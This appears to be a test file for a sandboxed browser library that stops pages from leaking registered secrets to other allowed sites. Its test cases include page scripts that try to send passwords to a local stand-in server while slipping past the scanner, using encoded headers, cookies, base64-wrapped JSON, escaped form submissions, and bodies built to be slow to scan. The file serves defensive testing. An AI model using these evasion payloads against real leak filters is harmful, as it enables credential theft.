// SPDX-License-Identifier: Apache-2.0
// The rule in SECURITY.md against a page's own requests. Over http the host reads the bytes; over https only
// Chrome's reports of the request are there to read.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { spawnSync } from "node:child_process";
import { once } from "node:events";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import https from "node:https";
import type net from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createBrowser, type ExfilAttemptEvent } from "../src/index.ts";

const dir = mkdtempSync(join(tmpdir(), "belljar-copies-"));
const file = (name: string) => join(dir, name);
function openssl(...args: string[]): void {
  const { status, stderr } = spawnSync("openssl", args, { encoding: "utf8" });
  if (status !== 0) throw new Error(stderr);
}
beforeAll(() => {
  writeFileSync(
    file("ext"),
    "basicConstraints=CA:FALSE\nsubjectAltName=IP:127.0.0.1\nextendedKeyUsage=serverAuth\n",
  );
  const subject = ["-nodes", "-newkey", "rsa:2048", "-subj"];
  openssl(
    "req",
    "-x509",
    "-days",
    "2",
    ...subject,
    "/CN=Belljar Test CA",
    "-keyout",
    file("ca.key"),
    "-out",
    file("ca.pem"),
  );
  openssl("req", ...subject, "/CN=127.0.0.1", "-keyout", file("key"), "-out", file("csr"));
  openssl(
    "x509",
    "-req",
    "-days",
    "2",
    "-in",
    file("csr"),
    "-CA",
    file("ca.pem"),
    "-CAkey",
    file("ca.key"),
    "-CAcreateserial",
    "-extfile",
    file("ext"),
    "-out",
    file("crt"),
  );
});
afterAll(() => rmSync(dir, { recursive: true, force: true }));

const secrets = {
  cyrillic: "пароль-😀n9",
  chinese: "密码secret9",
  euro: "pass€word1",
  slash: "new/pass1",
  digits: "41/pass99",
  windows: "C:\\new\\table",
  accents: 'clé "sécret"/n9',
  lines: "first\nsecond9",
  mixed: "a%b/c&d99",
  percent: "100%25",
  spaces: "%20%20",
};
const js = JSON.stringify;
/** A header can only carry bytes, so script writes other text as UTF-8 bytes. */
const bytes = (text: string) => `unescape(encodeURIComponent(${js(text)}))`;
const header = (value: string) => `fetch(to, { headers: { "x-d": ${value} } })`;
const post = (body: string) => `fetch(to, { method: "POST", body: ${body} })`;
const submit = (value: string, charset: string) => `new Promise((done) => {
  const frame = document.createElement("iframe"), form = document.createElement("form"), field = document.createElement("textarea");
  frame.name = "f" + Math.random(); field.name = "d"; field.value = ${js(value)}; form.append(field);
  Object.assign(form, { action: to, method: "POST", acceptCharset: ${js(charset)}, target: frame.name });
  document.body.append(frame, form); frame.onload = done; form.submit(); setTimeout(done, 1500);
})`;

const leaks: Array<[name: string, secret: keyof typeof secrets, script: string]> = [
  ["Cyrillic header", "cyrillic", header(bytes(secrets.cyrillic))],
  ["Chinese header", "chinese", header(bytes(secrets.chinese))],
  ["euro header", "euro", header(bytes(secrets.euro))],
  // Chrome leaves bytes that are not valid UTF-8, and some after them, out of what it reports of a paused request.
  ["raw Latin-1 header", "accents", header(js(secrets.accents))],
  ["invalid byte in front", "slash", header(js("\u00e9new/pass1"))],
  [
    "invalid bytes in front, in a plain header",
    "slash",
    `fetch(to, { headers: { accept: ${js("\u00ff\u00e9new/pass1")} } })`,
  ],
  [
    "cookie",
    "cyrillic",
    `(document.cookie = "c=" + ${js(secrets.cyrillic)}, fetch(to, { credentials: "include" }).finally(() => { document.cookie = "c=; Max-Age=0"; }))`,
  ],
  ["backslash in front, body", "slash", post(js("CORP\\new%252Fpass1"))],
  ["backslash in front, URL", "slash", `fetch(to + "?d=" + ${js("CORP\\new%252Fpass1")})`],
  ["percent sign in front", "digits", post(js("100%41%252Fpass99"))],
  ["mixed depths", "windows", post(js("C:%5c\\\\u006eew\\\\table"))],
  [
    "base64 of JSON",
    "accents",
    post(`btoa(JSON.stringify({ user: "me", password: ${js(secrets.accents)} }))`),
  ],
  [
    "base64 of JSON in a URL",
    "accents",
    `fetch(to + "?" + new URLSearchParams({ d: btoa(JSON.stringify({ password: ${js(secrets.accents)} })) }))`,
  ],
  ["windows-1252 form", "accents", submit(secrets.accents, "windows-1252")],
  ["windows-1252 form without the letters", "cyrillic", submit(secrets.cyrillic, "windows-1252")],
  ["line break in a form", "lines", submit(secrets.lines, "utf-8")],
  ["line break in a URL", "lines", `fetch(to + "?d=" + ${js(secrets.lines)})`],
  ["base64 of encodeURI", "mixed", post(`btoa(encodeURI(${js(secrets.mixed)}))`)],
];
const honest: string[] = [
  post(js("width:100%")),
  submit("two  spaces, 100 %", "utf-8"),
  `fetch(to + "?" + new URLSearchParams({ q: "two  spaces", code: "123456" }))`,
  header(js("a  b 654321")),
  header(js("\u00e9t\u00e9 \u00ff")),
  post(`JSON.stringify({ text: 'say "hi"\\n', css: "width:100%", path: "C:\\\\other" })`),
  submit("naïve 50% off", "windows-1252"),
];

/** Two of these are the site a secret belongs to and another one that is allowed. */
function pages(scheme: string) {
  const received: string[] = [];
  const listener: http.RequestListener = (req, res) => {
    const chunks: Buffer[] = [];
    req.on("data", (chunk: Buffer) => chunks.push(chunk));
    req.on("end", () => {
      if (req.method !== "OPTIONS" && req.url?.startsWith("/other"))
        received.push(
          `${req.url} ${req.headers["x-d"] ?? ""} ${req.headers.cookie ?? ""} ${Buffer.concat(chunks)}`,
        );
      res.writeHead(200, {
        "content-type": "text/html",
        "access-control-allow-origin": req.headers.origin ?? "*",
        "access-control-allow-headers": "x-d",
        "access-control-allow-credentials": "true",
      });
      res.end("<!doctype html><title>page</title>");
    });
  };
  const start = async () => {
    const cert = () => readFileSync(file("crt"), "utf8") + readFileSync(file("ca.pem"), "utf8");
    const server =
      scheme === "http"
        ? http.createServer(listener)
        : https.createServer({ key: readFileSync(file("key")), cert: cert() }, listener);
    server.listen(0, "127.0.0.1");
    await once(server, "listening");
    return { server, origin: `${scheme}://127.0.0.1:${(server.address() as net.AddressInfo).port}` };
  };
  return { received, start };
}

describe.each(["http", "https"])("a page's requests to another allowed site over %s", (scheme) => {
  test("no copy of a secret gets there, and everything else does", async () => {
    const { received, start } = pages(scheme);
    const [home, other] = [await start(), await start()];
    const events: ExfilAttemptEvent[] = [];
    const browser = createBrowser({
      warmPoolSize: 0,
      caBundlePem: readFileSync(file("ca.pem"), "utf8"),
      onExfilAttempt: (event) => events.push(event),
    });
    try {
      for (const [name, value] of Object.entries(secrets))
        browser.registerSecret(name, value, { allowedOrigins: [home.origin] });
      const session = await browser.open({ allow: [home.origin, other.origin] });
      await session.goto(`${home.origin}/`);
      const run = async (script: string) => {
        const fn = `async () => { const to = ${js(`${other.origin}/other`)}; try { await ${script}; } catch {} return document.title; }`;
        expect((await session.act({ op: "eval", fn })).value).toBe("page");
      };
      for (const [name, secret, script] of leaks) {
        events.length = 0;
        await run(script);
        expect([name, received, events[0]?.secretName]).toEqual([name, [], secret]);
      }
      for (const [index, script] of honest.entries()) {
        await run(script);
        expect([script, received.length]).toEqual([script, index + 1]);
      }
    } finally {
      await browser.close();
      home.server.close();
      other.server.close();
    }
  }, 90_000);

  test("a page that sends bodies made to be slow to scan keeps nobody else waiting", async () => {
    const { start } = pages(scheme);
    const [home, other] = [await start(), await start()];
    const browser = createBrowser({ warmPoolSize: 0, caBundlePem: readFileSync(file("ca.pem"), "utf8") });
    let last = performance.now();
    let longest = 0;
    const pulse = setInterval(() => {
      longest = Math.max(longest, performance.now() - last);
      last = performance.now();
    }, 2);
    try {
      for (let i = 0; i < 10; i++)
        browser.registerSecret(`k${i}`, `\\\\srv\\share${i}`, { allowedOrigins: [home.origin] });
      const session = await browser.open({ allow: [home.origin, other.origin] });
      await session.goto(`${home.origin}/`);
      for (const part of ["\\u005c", "\\u005cx", "\\\\srv\\shar%5c"]) {
        const send = `fetch(${js(`${other.origin}/other`)}, { method: "POST", body: ${js(part)}.repeat(${Math.ceil(6_000_000 / part.length)}) })`;
        longest = 0;
        await session.act({ op: "eval", fn: `() => ${send}.then(() => 1, () => 1)` });
        // Under a tenth of a second; the limit leaves room for a busy machine.
        expect([part, longest < 1_000]).toEqual([part, true]);
      }
    } finally {
      clearInterval(pulse);
      await browser.close();
      home.server.close();
      other.server.close();
    }
  }, 90_000);
});
